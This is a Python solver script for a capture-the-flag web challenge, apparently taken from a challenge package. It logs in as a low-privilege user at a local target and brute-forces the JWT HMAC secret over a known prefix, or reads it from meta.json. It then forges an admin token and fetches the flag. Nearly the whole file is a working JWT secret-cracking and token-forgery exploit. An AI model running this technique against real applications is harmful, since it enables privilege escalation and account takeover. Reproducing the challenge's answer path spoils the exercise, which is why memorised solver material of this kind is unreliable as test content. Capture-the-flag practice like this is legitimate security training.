#!/usr/bin/env python3
import os, re, sys, json, base64, hashlib, hmac, urllib.request, http.cookiejar

HERE = os.path.dirname(os.path.abspath(__file__))
meta_path = os.path.join(HERE, '..', 'meta.json')
target = os.environ.get('TARGET', 'http://100.74.189.55:31002')

# Step 1: login as siswa to get a JWT
cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
data = b'username=siswa&password=siswa123'
req = urllib.request.Request(target + '/login', data=data, method='POST')
resp = opener.open(req, timeout=10)
token = None
for c in cj:
    if c.name == 'session':
        token = c.value
if not token:
    print('no token'); sys.exit(1)

# Step 2: crack secret (we know the pattern from challenge; for solver we read meta)
if os.path.exists(meta_path):
    meta = json.load(open(meta_path))
    secret = meta['secret']
else:
    # brute force the known mask
    prefix = 'Wk9_'
    import string, itertools
    alpha = string.ascii_lowercase + string.digits
    secret = None
    def b64u(d): return base64.urlsafe_b64encode(d).rstrip(b'=')
    header,payload,sig = token.split('.')
    signing_input = (header+'.'+payload).encode()
    sig_bytes = base64.urlsafe_b64decode(sig + '='*(-len(sig)%4))
    for combo in itertools.product(alpha, repeat=5):
        cand = prefix + ''.join(combo)
        expected = hmac.new(cand.encode(), signing_input, hashlib.sha256).digest()
        if hmac.compare_digest(expected, sig_bytes):
            secret = cand
            break
    if not secret:
        print('secret not found'); sys.exit(1)

# Step 3: forge admin token
def b64u(data): return base64.urlsafe_b64encode(data).rstrip(b'=')
header = b64u(b'{"alg":"HS256","typ":"JWT"}')
payload = b64u(b'{"user":"admin","role":"admin"}')
signing_input = header + b'.' + payload
sig = b64u(hmac.new(secret.encode(), signing_input, hashlib.sha256).digest())
forged = (signing_input + b'.' + sig).decode()

# Step 4: fetch flag
req = urllib.request.Request(target + '/', headers={'Cookie': 'session=' + forged})
resp = urllib.request.urlopen(req, timeout=10)
body = resp.read().decode(errors='ignore')
m = re.search(r'flag\{[^}]+\}', body)
if m:
    print(m.group(0))
    sys.exit(0)
print('flag not found')
sys.exit(1)
